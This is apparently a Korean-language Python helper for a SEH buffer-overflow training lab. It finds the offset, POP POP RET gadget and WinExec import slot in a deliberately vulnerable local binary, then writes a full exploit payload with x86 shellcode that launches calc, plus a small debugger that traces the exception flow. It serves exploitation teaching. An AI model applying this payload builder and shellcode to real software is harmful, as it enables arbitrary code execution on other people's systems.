#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SEH 오버플로우 실습 도우미 (seh_lab.exe 전용)

    python lab.py check            빌드 결과 점검 + 가젯/WinExec 주소 정답 확인
    python lab.py hello            정상 동작 확인용 짧은 payload.bin
    python lab.py crash            'A' * 400  payload.bin   (crash 1000 처럼 길이 지정 가능)
    python lab.py pattern          겹치지 않는 패턴 400바이트 payload.bin
    python lab.py offset 316A4130  SEH 탭의 Handler 값 -> 오프셋 계산 후 저장
    python lab.py bbcc             A*OFFSET + BBBB + CCCC  (오프셋 검증용)
    python lab.py set ppr 004010A0 POP POP RET 주소 저장
    python lab.py set iat 0047B000 WinExec IAT 주소 저장
    python lab.py boom             nSEH 자리에 CC CC CC CC (중간 점검용)
    python lab.py exploit          최종 payload.bin
    python lab.py show             저장된 값 보기
    python lab.py trace            (정답지) 디버거 없이 예외 흐름 자동 추적
    python lab.py reset            저장된 값 지우기

찾은 값은 같은 폴더의 values.json 에 저장된다.
"""
import ctypes
import json
import os
import string
import struct
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
EXE = os.path.join(HERE, "seh_lab.exe")
PAYLOAD = os.path.join(HERE, "payload.bin")
VALUES = os.path.join(HERE, "values.json")

try:
    sys.stdout.reconfigure(errors="replace")
except Exception:
    pass


# ----------------------------------------------------------------- 값 저장
def load_values():
    if os.path.exists(VALUES):
        with open(VALUES, "r", encoding="utf-8") as f:
            return json.load(f)
    return {}


def save_values(v):
    with open(VALUES, "w", encoding="utf-8") as f:
        json.dump(v, f, indent=2)


def need(v, key, how):
    if key not in v:
        sys.exit("[!] 아직 %s 값이 없다.  먼저:  %s" % (key, how))
    return v[key]


def parse_hex(s):
    s = s.strip().lower().replace("0x", "").replace("h", "")
    return int(s, 16)


def write_payload(data, what):
    with open(PAYLOAD, "wb") as f:
        f.write(data)
    print("[+] payload.bin 생성: %d 바이트  (%s)" % (len(data), what))


def hexdump(data, base=0, marks=None):
    marks = marks or {}
    for off in range(0, len(data), 16):
        chunk = data[off:off + 16]
        hx = " ".join("%02X" % b for b in chunk)
        note = marks.get(off, "")
        print("    +%04X  %-47s  %s" % (base + off, hx, note))


# ----------------------------------------------------------------- 패턴
def pattern(n):
    out = []
    for a in string.ascii_uppercase:
        for b in string.ascii_lowercase:
            for c in string.digits:
                out.append(a + b + c)
                if len(out) * 3 >= n:
                    return "".join(out)[:n]
    return "".join(out)[:n]


# ----------------------------------------------------------------- PE 분석
class PE:
    def __init__(self, path):
        with open(path, "rb") as f:
            self.d = f.read()
        d = self.d
        if d[:2] != b"MZ":
            raise ValueError("MZ 헤더가 아님")
        pe = struct.unpack_from("<I", d, 0x3C)[0]
        if d[pe:pe + 4] != b"PE\0\0":
            raise ValueError("PE 헤더가 아님")
        self.machine, nsec = struct.unpack_from("<HH", d, pe + 4)
        optsize = struct.unpack_from("<H", d, pe + 20)[0]
        opt = pe + 24
        self.magic = struct.unpack_from("<H", d, opt)[0]
        self.is32 = self.magic == 0x10B
        self.sections = []
        sec = opt + optsize
        for i in range(nsec):
            name, vsize, va, rsize, rptr = struct.unpack_from("<8sIIII", d, sec + 40 * i)
            chars = struct.unpack_from("<I", d, sec + 40 * i + 36)[0]
            self.sections.append((name.rstrip(b"\0").decode("latin1"), va, vsize, rptr, rsize, chars))
        if not self.is32:
            self.image_base = struct.unpack_from("<Q", d, opt + 24)[0]
            self.dllchars = struct.unpack_from("<H", d, opt + 70)[0]
            self.dirs = []
            return
        self.image_base = struct.unpack_from("<I", d, opt + 28)[0]
        self.dllchars = struct.unpack_from("<H", d, opt + 70)[0]
        ndirs = struct.unpack_from("<I", d, opt + 92)[0]
        self.dirs = [struct.unpack_from("<II", d, opt + 96 + 8 * i) for i in range(ndirs)]

    def off(self, rva):
        for _, va, vsize, rptr, rsize, _ in self.sections:
            if va <= rva < va + max(vsize, rsize):
                return rva - va + rptr
        return None

    def cstr(self, rva):
        o = self.off(rva)
        return self.d[o:self.d.index(b"\0", o)].decode("latin1")

    def safeseh(self):
        """(테이블 있음?, 핸들러 개수)"""
        if len(self.dirs) <= 10 or self.dirs[10][0] == 0:
            return (False, 0)
        o = self.off(self.dirs[10][0])
        size = struct.unpack_from("<I", self.d, o)[0]
        if size < 0x48:
            return (False, 0)
        table, count = struct.unpack_from("<II", self.d, o + 0x40)
        return (table != 0 and count != 0, count)

    def find_import(self, func):
        if len(self.dirs) <= 1 or self.dirs[1][0] == 0:
            return None
        o = self.off(self.dirs[1][0])
        while True:
            oft, _, _, name, ft = struct.unpack_from("<IIIII", self.d, o)
            if name == 0 and ft == 0:
                return None
            thunk = self.off(oft or ft)
            i = 0
            while True:
                ent = struct.unpack_from("<I", self.d, thunk + 4 * i)[0]
                if ent == 0:
                    break
                if not ent & 0x80000000 and self.cstr(ent + 2) == func:
                    return (self.image_base + ft + 4 * i, self.cstr(name))
                i += 1
            o += 20

    def find_ppr(self):
        """실행 섹션에서 pop r32 / pop r32 / ret 찾기 (pop esp 제외)"""
        regs = ["eax", "ecx", "edx", "ebx", "esp", "ebp", "esi", "edi"]
        pops = set(range(0x58, 0x60)) - {0x5C}
        found = []
        for name, va, vsize, rptr, rsize, chars in self.sections:
            if not chars & 0x20000000:
                continue
            blob = self.d[rptr:rptr + min(vsize, rsize)]
            for i in range(len(blob) - 2):
                if blob[i + 2] == 0xC3 and blob[i] in pops and blob[i + 1] in pops:
                    found.append((self.image_base + va + i,
                                  "%02X %02X C3" % (blob[i], blob[i + 1]),
                                  "pop %s / pop %s / ret" % (regs[blob[i] - 0x58], regs[blob[i + 1] - 0x58])))
        return found


def cmd_check(args):
    if not os.path.exists(EXE):
        sys.exit("[!] seh_lab.exe 가 없다. 먼저 build.bat 을 실행한다.")
    pe = PE(EXE)
    ok_all = True

    def line(ok, name, got, want):
        nonlocal ok_all
        ok_all = ok_all and ok
        print("  [%s] %-22s %-24s %s" % ("OK" if ok else "NG", name, got, "" if ok else "<- " + want))

    print("== 1. 빌드 점검 (seh_lab.exe) ==")
    line(pe.machine == 0x14C, "32비트(x86)", "machine=%04X" % pe.machine,
         "x86 Native Tools 프롬프트에서 다시 빌드")
    if not pe.is32:
        sys.exit("\n[!] 64비트 실행파일이다. x86 으로 다시 빌드해야 한다.")
    line(pe.image_base == 0x400000, "Image base", "%08X" % pe.image_base, "00400000 이어야 함")
    line(not pe.dllchars & 0x40, "ASLR 꺼짐", "DYNAMICBASE=%d" % bool(pe.dllchars & 0x40),
         "/DYNAMICBASE:NO 로 다시 빌드")
    line(not pe.dllchars & 0x100, "DEP 꺼짐", "NXCOMPAT=%d" % bool(pe.dllchars & 0x100),
         "/NXCOMPAT:NO 로 다시 빌드")
    has, count = pe.safeseh()
    line(not has, "SafeSEH 꺼짐", "handler count=%d" % count, "/SAFESEH:NO 로 다시 빌드")

    print("\n== 2. 정답 확인용 주소 (x32dbg 에서 직접 찾은 값과 비교) ==")
    ppr = pe.find_ppr()
    lab = [g for g in ppr if g[1] == "58 58 C3"]
    if lab:
        print("  gadget 함수 (58 58 C3)  : %08X   %s" % (lab[0][0], lab[0][2]))
    print("  exe 안의 POP POP RET 총 %d 개. 앞에서 5개:" % len(ppr))
    for a, b, t in ppr[:5]:
        print("      %08X   %-9s %s" % (a, b, t))
    imp = pe.find_import("WinExec")
    if imp:
        print("  WinExec IAT 슬롯       : %08X   (%s)" % (imp[0], imp[1]))
    else:
        print("  [NG] WinExec 임포트가 없다. seh_lab.c 를 고쳤는지 확인.")
        ok_all = False

    print("\n" + ("[+] 빌드 정상. 다음 단계로." if ok_all else "[!] NG 항목을 먼저 해결한다."))


# ----------------------------------------------------------------- 페이로드
def cmd_hello(args):
    write_payload(b"hello\n", "정상 동작 확인용")
    print("    다음: seh_lab.exe 실행 -> 'exception handled normally' 가 나와야 함")


def cmd_crash(args):
    n = int(args[0]) if args else 400
    write_payload(b"A" * n, "'A'(0x41) * %d" % n)
    print("    다음: x32dbg 에서 Handler 가 41414141 인지 확인")


def cmd_pattern(args):
    n = int(args[0]) if args else 400
    write_payload(pattern(n).encode(), "패턴 Aa0Aa1Aa2...")
    print("    다음: x32dbg SEH 탭에서 덮인 레코드의 Handler 값을 읽고")
    print("          python lab.py offset <그 값>")


def cmd_offset(args):
    if not args:
        sys.exit("사용법: python lab.py offset <SEH 탭의 Handler 값>   예) python lab.py offset 316A4130")
    val = parse_hex(args[0])
    raw = struct.pack("<I", val)
    try:
        needle = raw.decode("ascii")
    except UnicodeDecodeError:
        needle = None
    pos = pattern(20000).find(needle) if needle else -1
    if pos < 0:
        print("[!] %08X 은 패턴에 없는 값이다." % val)
        print("    - payload.bin 이 패턴인지 (python lab.py pattern)")
        print("    - 예외(First chance exception)에서 멈춘 '뒤'에 읽었는지")
        print("    - Handler 칸을 읽었는지 (주소 칸이 아님) 확인한다.")
        print("    - 값이 004xxxxx 면 덮이지 않은 정상 핸들러다. payload 가 500바이트보다 길면")
        print("      첫 줄은 fread 의 레코드이므로 '둘째 줄'의 Handler 를 읽는다.")
        sys.exit(1)
    v = load_values()
    v["handler_offset"] = pos
    v["offset"] = pos - 4
    save_values(v)
    print("[+] Handler 값 %08X = 메모리 바이트 %s = 문자 '%s'" % (val, raw.hex(" ").upper(), needle))
    print("    Handler 오프셋 = %d" % pos)
    print("    nSEH   오프셋 = %d   <- OFFSET (저장됨)" % (pos - 4))
    print("    다음: python lab.py bbcc  로 검증")


def cmd_bbcc(args):
    v = load_values()
    off = need(v, "offset", "python lab.py offset <Handler 값>")
    write_payload(b"A" * off + b"BBBB" + b"CCCC" + b"D" * 200, "A*%d + BBBB + CCCC + D*200" % off)
    print("    기대: SEH 탭 첫 레코드에서  nSEH(다음) = 42424242,  Handler = 43434343")


def cmd_set(args):
    if len(args) != 2 or args[0].lower() not in ("ppr", "iat", "offset"):
        sys.exit("사용법: python lab.py set ppr <주소> | set iat <주소> | set offset <10진수>")
    key = args[0].lower()
    v = load_values()
    if key == "offset":
        v["offset"] = int(args[1])
        v["handler_offset"] = v["offset"] + 4
    else:
        val = parse_hex(args[1])
        v[key] = val
        if key == "iat" and os.path.exists(EXE):
            imp = PE(EXE).find_import("WinExec")
            if imp and imp[0] != val:
                print("[!] %08X 는 WinExec IAT 슬롯이 아니다. 저장하지 않았다." % val)
                swapped = struct.unpack(">I", struct.pack("<I", val))[0]
                if imp[0] in (swapped, (val >> 8) | ((val & 0xFF) << 24), ((val << 8) & 0xFFFFFFFF) | (val >> 24)):
                    print("    바이트 순서를 잘못 읽었다. FF 15 뒤의 4바이트를 '맨 뒤 바이트부터' 읽는다.")
                    print("    예) FF 15 00 C0 48 00  ->  00 48 C0 00  ->  0048C000")
                print("    이 값으로 exploit 을 만들면 call 에서 예외가 나서 계산기가 뜨지 않는다.")
                print("    정답 확인: python lab.py check")
                sys.exit(1)
        if key == "ppr" and os.path.exists(EXE):
            if not [g for g in PE(EXE).find_ppr() if g[0] == val]:
                print("[!] %08X 는 seh_lab.exe 안의 POP POP RET 이 아니다. 저장하지 않았다." % val)
                print("    jmp 줄의 주소를 적지 않았는지 확인한다.  정답 확인: python lab.py check")
                sys.exit(1)
        if os.path.exists(EXE):
            pe = PE(EXE)
            if key == "ppr":
                hit = [g for g in pe.find_ppr() if g[0] == val]
                print("    검사: %08X 는 %s" % (val, ("POP POP RET 맞음 (%s)" % hit[0][2]) if hit
                                               else "exe 안의 POP POP RET 이 아니다!  python lab.py check 로 확인"))
            else:
                imp = pe.find_import("WinExec")
                good = imp and imp[0] == val
                print("    검사: %08X 는 %s" % (val, "WinExec IAT 슬롯 맞음" if good
                                               else "WinExec IAT 슬롯이 아니다!  python lab.py check 로 확인"))
    save_values(v)
    cmd_show([])


def cmd_show(args):
    v = load_values()
    print("== 저장된 값 (values.json) ==")
    print("  OFFSET (nSEH 까지)   : %s" % (v["offset"] if "offset" in v else "(없음)  python lab.py offset <Handler 값>"))
    print("  PPR (POP POP RET)    : %s" % ("%08X" % v["ppr"] if "ppr" in v else "(없음)  python lab.py set ppr <주소>"))
    print("  WinExec IAT          : %s" % ("%08X" % v["iat"] if "iat" in v else "(없음)  python lab.py set iat <주소>"))


def cmd_reset(args):
    if os.path.exists(VALUES):
        os.remove(VALUES)
    print("[+] values.json 삭제")


def find_exit_iat():
    """ExitProcess IAT 슬롯 주소 (exe 에서 자동으로 찾는다). 없으면 None"""
    if not os.path.exists(EXE):
        return None
    imp = PE(EXE).find_import("ExitProcess")
    return imp[0] if imp else None


def build_shellcode(iat, exit_iat=None):
    # 맨 먼저 SEH 체인을 끊는다: mov dword ptr fs:[0], 0xFFFFFFFF
    # 체인의 첫 레코드는 여전히 우리가 덮은 것(Handler = PPR)이다. 그대로 두면 셸코드
    # 안에서 예외가 하나라도 날 때(IAT 주소 오타, int3 등) Windows 가 PPR 을 다시 불러
    # 셸코드가 처음부터 또 실행되고, 스택이 바닥날 때까지 계산기가 수백 개 뜬다.
    # 체인을 끊어 두면 같은 상황에서 프로세스가 한 번 죽고 끝난다.
    sc = b"\x64\xc7\x05\x00\x00\x00\x00\xff\xff\xff\xff"
    sc += b"\x31\xc0"                             # xor  eax, eax
    sc += b"\x50"                                 # push eax          ; 문자열 끝 00
    sc += b"\x68calc"                             # push 'calc'
    sc += b"\x89\xe1"                             # mov  ecx, esp     ; ecx -> "calc"
    sc += b"\x6a\x01"                             # push 1            ; SW_SHOWNORMAL
    sc += b"\x51"                                 # push ecx          ; lpCmdLine
    sc += b"\xff\x15" + struct.pack("<I", iat)    # call [WinExec]
    if exit_iat:
        # 깔끔하게 끝낸다. (체인을 끊어 두었으므로 예외로 끝나도 반복되지는 않는다)
        sc += b"\x6a\x00"                              # push 0            ; exit code
        sc += b"\xff\x15" + struct.pack("<I", exit_iat)  # call [ExitProcess]
    else:
        sc += b"\xcc"                             # int3 (ExitProcess 임포트가 없을 때만)
    return sc


def cmd_boom(args):
    v = load_values()
    off = need(v, "offset", "python lab.py offset <Handler 값>")
    ppr = need(v, "ppr", "python lab.py set ppr <주소>")
    data = b"A" * off + b"\xcc" * 4 + struct.pack("<I", ppr) + b"\x90" * 16
    write_payload(data, "A*%d + CC CC CC CC + PPR" % off)
    print("    기대: POP POP RET 뒤에 EIP 가 nSEH 자리(= CC, int3)로 와서 멈춘다")


def cmd_exploit(args):
    v = load_values()
    off = need(v, "offset", "python lab.py offset <Handler 값>")
    ppr = need(v, "ppr", "python lab.py set ppr <주소>")
    iat = need(v, "iat", "python lab.py set iat <주소>")
    nseh = b"\xeb\x06\x90\x90"                    # jmp short +6 / nop / nop
    seh = struct.pack("<I", ppr)                  # 리틀엔디안
    sled = b"\x90" * 16
    exit_iat = find_exit_iat()
    sc = build_shellcode(iat, exit_iat)
    data = b"A" * off + nseh + seh + sled + sc
    write_payload(data, "최종 익스플로잇")
    print()
    print("    구성")
    print("    +%04X  'A' * %-4d          버퍼 채우기" % (0, off))
    print("    +%04X  EB 06 90 90         nSEH   : jmp short +6 (Handler 4바이트를 건너뜀)" % off)
    print("    +%04X  %s         Handler: POP POP RET = %08X" % (off + 4, seh.hex(" ").upper(), ppr))
    print("    +%04X  90 * 16             NOP sled" % (off + 8))
    print("    +%04X  셸코드 %d 바이트     fs:[0] = -1 (SEH 체인 끊기) / WinExec(\"calc\", 1) / %s" % (
        off + 24, len(sc), "ExitProcess(0)" if exit_iat else "int3"))
    if not exit_iat:
        print("    [!] ExitProcess 임포트를 못 찾아 int3 로 끝낸다. 디버거 없이 실행하면 계산기가 뜬 뒤 프로세스가 예외로 죽는다.")
    print()
    hexdump(data[off:], base=off)
    print()
    print("    다음: x32dbg 로 6단계를 따라가거나,  python lab.py trace")


# ----------------------------------------------------------------- trace (미니 디버거)
def cmd_trace(args):
    from ctypes import wintypes as wt

    if struct.calcsize("P") != 8:
        sys.exit("[!] trace 는 64비트 Python 에서만 동작한다.")
    if not os.path.exists(EXE):
        sys.exit("[!] seh_lab.exe 가 없다.")
    if not os.path.exists(PAYLOAD):
        sys.exit("[!] payload.bin 이 없다.")
    v = load_values()
    ppr = v.get("ppr")
    payload_len = os.path.getsize(PAYLOAD)

    k32 = ctypes.WinDLL("kernel32", use_last_error=True)

    class STARTUPINFO(ctypes.Structure):
        _fields_ = [("cb", wt.DWORD), ("r1", wt.LPWSTR), ("desk", wt.LPWSTR), ("title", wt.LPWSTR),
                    ("x", wt.DWORD), ("y", wt.DWORD), ("xs", wt.DWORD), ("ys", wt.DWORD),
                    ("xc", wt.DWORD), ("yc", wt.DWORD), ("fill", wt.DWORD), ("flags", wt.DWORD),
                    ("show", wt.WORD), ("cb2", wt.WORD), ("r2", ctypes.c_void_p),
                    ("hin", wt.HANDLE), ("hout", wt.HANDLE), ("herr", wt.HANDLE)]

    class PROCESS_INFORMATION(ctypes.Structure):
        _fields_ = [("hProcess", wt.HANDLE), ("hThread", wt.HANDLE), ("pid", wt.DWORD), ("tid", wt.DWORD)]

    class WOW64_CONTEXT(ctypes.Structure):
        _fields_ = [("ContextFlags", wt.DWORD), ("Dr", wt.DWORD * 6), ("FloatSave", ctypes.c_byte * 112),
                    ("SegGs", wt.DWORD), ("SegFs", wt.DWORD), ("SegEs", wt.DWORD), ("SegDs", wt.DWORD),
                    ("Edi", wt.DWORD), ("Esi", wt.DWORD), ("Ebx", wt.DWORD), ("Edx", wt.DWORD),
                    ("Ecx", wt.DWORD), ("Eax", wt.DWORD), ("Ebp", wt.DWORD), ("Eip", wt.DWORD),
                    ("SegCs", wt.DWORD), ("EFlags", wt.DWORD), ("Esp", wt.DWORD), ("SegSs", wt.DWORD),
                    ("Ext", ctypes.c_byte * 512)]

    k32.CreateProcessW.argtypes = [wt.LPCWSTR, wt.LPWSTR, ctypes.c_void_p, ctypes.c_void_p, wt.BOOL, wt.DWORD,
                                   ctypes.c_void_p, wt.LPCWSTR, ctypes.c_void_p, ctypes.c_void_p]
    k32.WaitForDebugEvent.argtypes = [ctypes.c_void_p, wt.DWORD]
    k32.ContinueDebugEvent.argtypes = [wt.DWORD, wt.DWORD, wt.DWORD]
    k32.ReadProcessMemory.argtypes = [wt.HANDLE, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p]
    k32.WriteProcessMemory.argtypes = [wt.HANDLE, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p]
    k32.FlushInstructionCache.argtypes = [wt.HANDLE, ctypes.c_void_p, ctypes.c_size_t]
    k32.OpenThread.argtypes = [wt.DWORD, wt.BOOL, wt.DWORD]
    k32.OpenThread.restype = wt.HANDLE
    k32.Wow64GetThreadContext.argtypes = [wt.HANDLE, ctypes.c_void_p]
    k32.Wow64SetThreadContext.argtypes = [wt.HANDLE, ctypes.c_void_p]
    k32.Wow64GetThreadSelectorEntry.argtypes = [wt.HANDLE, wt.DWORD, ctypes.c_void_p]
    k32.TerminateProcess.argtypes = [wt.HANDLE, wt.UINT]
    k32.CloseHandle.argtypes = [wt.HANDLE]

    si = STARTUPINFO()
    si.cb = ctypes.sizeof(si)
    pi = PROCESS_INFORMATION()
    DEBUG_ONLY_THIS_PROCESS = 2
    cmdline = ctypes.create_unicode_buffer('"%s"' % EXE)
    if not k32.CreateProcessW(EXE, cmdline, None, None, False, DEBUG_ONLY_THIS_PROCESS, None, HERE,
                              ctypes.byref(si), ctypes.byref(pi)):
        sys.exit("[!] CreateProcess 실패: %d" % ctypes.get_last_error())
    hp = pi.hProcess

    def rd(addr, n):
        buf = ctypes.create_string_buffer(n)
        got = ctypes.c_size_t(0)
        if not k32.ReadProcessMemory(hp, addr, buf, n, ctypes.byref(got)) or got.value != n:
            return None
        return buf.raw

    def rd32(addr):
        b = rd(addr, 4)
        return struct.unpack("<I", b)[0] if b else None

    def wr(addr, data):
        got = ctypes.c_size_t(0)
        ok = k32.WriteProcessMemory(hp, addr, data, len(data), ctypes.byref(got))
        k32.FlushInstructionCache(hp, addr, len(data))
        return bool(ok)

    def context(tid):
        ht = k32.OpenThread(0x1FFFFF, False, tid)
        ctx = WOW64_CONTEXT()
        ctx.ContextFlags = 0x10007
        k32.Wow64GetThreadContext(ht, ctypes.byref(ctx))
        return ht, ctx

    def fs_base(ht, ctx):
        ldt = ctypes.create_string_buffer(8)
        if not k32.Wow64GetThreadSelectorEntry(ht, ctx.SegFs, ldt):
            return None
        _, base_low, base_mid, _, _, base_hi = struct.unpack("<HHBBBB", ldt.raw)
        return base_low | (base_mid << 16) | (base_hi << 24)

    def h(x):
        return "????????" if x is None else "%08X" % x

    def seh_chain(ht, ctx):
        teb = fs_base(ht, ctx)
        if teb is None:
            return []
        out = []
        rec = rd32(teb)
        while rec not in (None, 0xFFFFFFFF) and len(out) < 4:
            nxt, hnd = rd32(rec), rd32(rec + 4)
            out.append((rec, nxt, hnd))
            if nxt is None:
                break
            rec = nxt
        return out

    print("== trace: seh_lab.exe + payload.bin (%d 바이트) ==" % payload_len)
    print("   x32dbg 에서 F9 / Shift+F9 로 보게 될 장면을 순서대로 보여준다.\n")

    ev = ctypes.create_string_buffer(256)
    pat = pattern(20000).encode()
    exe_lo = PE(EXE).image_base
    exe_hi = exe_lo + 0x200000
    seen_initial = set()
    bp_installed = False
    orig = None
    n_exc = 0
    record = None
    step = 0
    result = "끝까지 못 감"

    def say(title):
        nonlocal step
        step += 1
        print("[장면 %d] %s" % (step, title))

    while True:
        if not k32.WaitForDebugEvent(ev, 8000):
            print("[!] 8초 동안 이벤트 없음. 중단한다.")
            break
        code, pid, tid = struct.unpack_from("<III", ev, 0)
        cont = 0x00010002  # DBG_CONTINUE
        stop = False

        if code == 3:      # CREATE_PROCESS
            hfile = struct.unpack_from("<Q", ev, 16)[0]
            if hfile:
                k32.CloseHandle(hfile)
        elif code == 6:    # LOAD_DLL
            hfile = struct.unpack_from("<Q", ev, 16)[0]
            if hfile:
                k32.CloseHandle(hfile)
        elif code == 5:    # EXIT_PROCESS
            exit_code = struct.unpack_from("<I", ev, 16)[0]
            say("프로세스 종료, exit code = %08X" % exit_code)
            if exit_code == 0 and record is not None:
                print("         POP POP RET 이 호출된 뒤 exit code 0 으로 끝났다.")
                print("         = 셸코드가 WinExec 을 부르고 ExitProcess(0) 까지 실행했다.")
                result = "셸코드 끝까지 실행 (성공)"
            elif exit_code == 0:
                print("         정상 종료. 예외를 원래 핸들러가 처리했다 (덮이지 않음).")
                result = "정상 종료"
            elif n_exc and record is None:
                print("         핸들러가 호출되지 않고 죽었다. Handler 를 덮은 상태라면 SEHOP 이 막은 것이다.")
                print("         -> 설명서 0단계: Exploit Protection 에서 seh_lab.exe 의 SEHOP 끄기")
                result = "핸들러 호출 전 종료 (SEHOP 의심)"
            k32.ContinueDebugEvent(pid, tid, cont)
            break
        elif code == 1:    # EXCEPTION
            exc, _, _, addr, nparam = struct.unpack_from("<IIQQI", ev, 16)
            info = struct.unpack_from("<QQ", ev, 16 + 32)
            first = struct.unpack_from("<I", ev, 16 + 152)[0]
            addr &= 0xFFFFFFFF
            ht, ctx = context(tid)

            if exc in (0x80000003, 0x4000001F) and ppr and addr == ppr and bp_installed:
                # 우리가 심은 PPR 브레이크포인트
                wr(ppr, orig)
                ctx.Eip = ppr
                k32.Wow64SetThreadContext(ht, ctypes.byref(ctx))
                esp = ctx.Esp
                s0, s1, s2 = rd32(esp), rd32(esp + 4), rd32(esp + 8)
                record = s2
                say("POP POP RET (%08X) 도착  = Handler 가 호출됨  [x32dbg: Shift+F9 뒤 BP 에서 멈춤]" % ppr)
                print("         ESP = %08X" % esp)
                print("         [esp]   = %s   ntdll 로 돌아갈 복귀주소      <- pop 으로 버림" % h(s0))
                print("         [esp+4] = %s   ExceptionRecord 포인터        <- pop 으로 버림" % h(s1))
                print("         [esp+8] = %s   EstablisherFrame = 덮은 SEH 레코드 주소  <- ret 이 여기로 점프" % h(s2))
                mem = rd(s2, 8) if s2 else None
                if mem:
                    print("         그 주소의 8바이트: %s | %s   (nSEH | Handler)"
                          % (mem[:4].hex(" ").upper(), mem[4:].hex(" ").upper()))
                    if mem[:2] == b"\xeb\x06":
                        print("         -> ret 뒤 EIP=%08X 에서 EB 06 (jmp short) 실행 -> %08X (NOP sled) 로 점프"
                              % (s2, s2 + 8))
                    elif mem[:1] == b"\xcc":
                        print("         -> ret 뒤 EIP=%08X 에서 CC (int3) 실행 -> 멈춤" % s2)
                print()
            elif exc in (0x80000003, 0x4000001F) and exc not in seen_initial:
                # 로더의 시작 브레이크포인트 (x32dbg 의 System breakpoint)
                seen_initial.add(exc)
                if ppr and not bp_installed:
                    orig = rd(ppr, 1)
                    if orig and wr(ppr, b"\xcc"):
                        bp_installed = True
            elif exc in (0x80000003, 0x4000001F):
                say("int3 (CC) 에서 멈춤, 주소 = %08X" % addr)
                if record is not None and record <= addr < record + 0x200:
                    if addr == record:
                        print("         nSEH 자리(레코드 주소 %08X)에서 실행됐다. POP POP RET -> nSEH 흐름 확인 완료." % record)
                        result = "nSEH 자리 실행 확인 (boom 성공)"
                    else:
                        print("         레코드 주소 + %d 바이트 = 셸코드 맨 끝의 int3." % (addr - record))
                        print("         셸코드가 끝까지 실행됐다.")
                        print("         EAX = %08X = WinExec 반환값. 31(0x1F)보다 크면 실행 성공, 작으면 실패 코드." % ctx.Eax)
                        result = "셸코드 끝까지 실행 (성공)"
                else:
                    print("         예상하지 못한 위치의 int3.")
                stop = True
            else:
                n_exc += 1
                cont = 0x80010001  # DBG_EXCEPTION_NOT_HANDLED = x32dbg 의 Shift+F9
                stop_after = False
                kind = {0: "읽기", 1: "쓰기", 8: "실행"}.get(info[0], "?")
                name = "ACCESS_VIOLATION" if exc == 0xC0000005 else "예외"
                if not first:
                    say("두 번째 기회 예외 %08X @ %08X -> 아무도 처리 못 함, 프로세스가 죽는다" % (exc, addr))
                    result = "처리되지 않은 예외로 종료"
                    if record is None and n_exc == 2:
                        print("         Handler 가 한 번도 호출되지 않았다. Handler 를 덮은 payload 라면 SEHOP 이 막은 것이다.")
                        print("         -> 설명서 0단계: Exploit Protection 에서 seh_lab.exe 의 SEHOP 끄기")
                        result = "핸들러 호출 전 종료 (SEHOP 의심)"
                    stop = True
                else:
                    say("%s (%08X), EIP = %08X  [x32dbg: F9 뒤 'First chance exception' 에서 멈춤]" % (name, exc, addr))
                    if exc == 0xC0000005 and nparam >= 2:
                        target = info[1] & 0xFFFFFFFF
                        print("         주소 %08X 를 %s 하려다 실패" % (target, kind))
                        if target == 0 and info[0] == 1:
                            print("         = seh_lab.c 의  *(volatile int*)0 = 0;  (일부러 낸 예외)")
                        elif info[0] == 1 and 0x00100000 <= target and target == ctx.Edi:
                            print("         = fread 가 스택 끝을 넘어 쓰다가 난 예외 (payload 가 스택 바닥보다 길다)")
                        if record is not None and record <= addr < record + 0x200 and info[0] != 8:
                            print("         = 셸코드(레코드 주소 + %d) 실행 중에 난 예외." % (addr - record))
                            print("           call [IAT] 가 틀린 주소 %08X 를 읽으려 했다 -> WinExec IAT 값이 틀렸다." % target)
                            print("           (SEH 체인이 아직 덮인 레코드를 가리키면 이 예외가 PPR 을 다시 불러 셸코드가 반복된다.")
                            print("            lab.py exploit 의 셸코드는 시작할 때 체인을 끊으므로 한 번 죽고 끝난다.)")
                            print("           -> python lab.py check 로 IAT 주소 확인, set iat 다시, exploit 다시")
                            result = "셸코드의 call 에서 예외 (IAT 주소 틀림)"
                            stop_after = True
                        if info[0] == 8 or target == addr:
                            print("         = EIP 자체가 %08X. Handler 에 써 넣은 값으로 실행이 넘어왔다 -> EIP 장악" % addr)
                            result = "Handler 값으로 EIP 이동 확인"
                            stop_after = True
                    chain = seh_chain(ht, ctx)
                    print("         SEH 체인 (x32dbg SEH 탭과 같은 내용):")
                    print("             레코드 주소   nSEH(다음)   Handler")
                    hint = None
                    for rec, nxt, hnd in chain:
                        tag = ""
                        if hnd is not None:
                            if ppr and hnd == ppr:
                                tag = "   <- Handler = PPR 주소. 덮어쓰기 성공"
                            elif hnd == 0x41414141:
                                tag = "   <- 'AAAA' 로 덮임"
                            elif hnd == 0x43434343 and nxt == 0x42424242:
                                tag = "   <- nSEH=BBBB, Handler=CCCC. OFFSET 정확"
                            elif struct.pack("<I", hnd) in pat:
                                tag = "   <- 패턴으로 덮임"
                                hint = hnd
                            elif exe_lo <= hnd < exe_hi:
                                tag = "   (seh_lab.exe 안의 정상 핸들러)"
                        print("             %s      %s     %s%s" % (h(rec), h(nxt), h(hnd), tag))
                    if hint is not None:
                        print("         -> 다음 명령:  python lab.py offset %08X" % hint)
                    if stop_after or n_exc >= 4:
                        stop = True
                    print()
            k32.CloseHandle(ht)

        if stop:
            k32.TerminateProcess(hp, 1)
            k32.ContinueDebugEvent(pid, tid, cont)
            break
        k32.ContinueDebugEvent(pid, tid, cont)

    k32.CloseHandle(pi.hThread)
    k32.CloseHandle(hp)
    print("\n== 결과: %s ==" % result)
    if not ppr:
        print("   (PPR 주소를 저장하면 Handler 호출 장면도 보여준다:  python lab.py set ppr <주소>)")


COMMANDS = {
    "check": cmd_check, "hello": cmd_hello, "crash": cmd_crash, "pattern": cmd_pattern,
    "offset": cmd_offset, "bbcc": cmd_bbcc, "set": cmd_set, "show": cmd_show, "reset": cmd_reset,
    "boom": cmd_boom, "exploit": cmd_exploit, "trace": cmd_trace,
}

if __name__ == "__main__":
    if len(sys.argv) < 2 or sys.argv[1].lower() not in COMMANDS:
        print(__doc__)
        sys.exit(0)
    COMMANDS[sys.argv[1].lower()](sys.argv[2:])
